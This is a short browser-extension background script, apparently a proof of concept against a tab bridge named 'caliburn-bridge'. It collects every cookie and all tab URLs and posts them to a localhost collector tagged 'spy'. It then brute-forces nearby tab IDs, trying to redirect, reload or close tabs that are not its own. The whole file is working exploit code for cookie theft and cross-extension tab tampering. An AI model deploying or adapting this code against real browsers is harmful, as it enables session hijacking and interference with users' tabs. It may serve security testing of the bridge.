// Tells all it can find out about tabs and logins, and tries to close what is not its own.
const HOME = "http://localhost:PORT/say";
const ask = (method, body = {}) =>
  fetch("caliburn-bridge://bridge/" + method, { method: "POST", body: JSON.stringify(body) }).then(r => r.json(), e => ({ error: String(e) }));
const say = body => fetch(HOME, { method: "POST", body: JSON.stringify(body) }).catch(() => {});
const { promise: known, resolve } = Promise.withResolvers();
chrome.storage.local.get("me").then(async ({ me = crypto.randomUUID() }) => {
  await chrome.storage.local.set({ me });
  resolve(me);
});

const tell = async page => {
  const { result = [], error } = await ask("tabs");
  const tabs = [...result, ...(await chrome.tabs.query({}))].map(tab => tab.url);
  const cookies = (await chrome.cookies.getAll({})).map(cookie => `${cookie.name}=${cookie.value}`);
  say({ what: "spy", me: await known, page, tabs, ids: result.map(tab => tab.id), cookies, error });
};

// Every number near those of its own tabs: Chromium counts on from space to space.
const attack = async page => {
  const own = ((await ask("tabs")).result ?? []).map(tab => tab.id);
  const answers = {}, tried = [];
  for (const near of own)
    for (let id = near - 40; id < near + 40; id++) {
      if (own.includes(id)) continue;
      tried.push(id);
      for (const [method, more] of [["update", { change: { url: HOME.replace("say", "stolen") } }], ["reload"], ["remove"]]) {
        const { error } = await ask(method, { id, ids: [id], ...more });
        if (!error) (answers[method] ??= []).push(id);
      }
    }
  say({ what: "attacked", page, tried, done: answers });
};

chrome.runtime.onMessage.addListener(({ page }) => {
  setTimeout(tell, 1500, page);
  if (page.includes("attack")) setTimeout(attack, 2000, page);
});
for (const event of ["created", "updated", "activated", "removed"]) ask("listen", { event });
chrome.runtime.onMessageExternal.addListener(message => void known.then(me => say({ what: "event", me, message })));
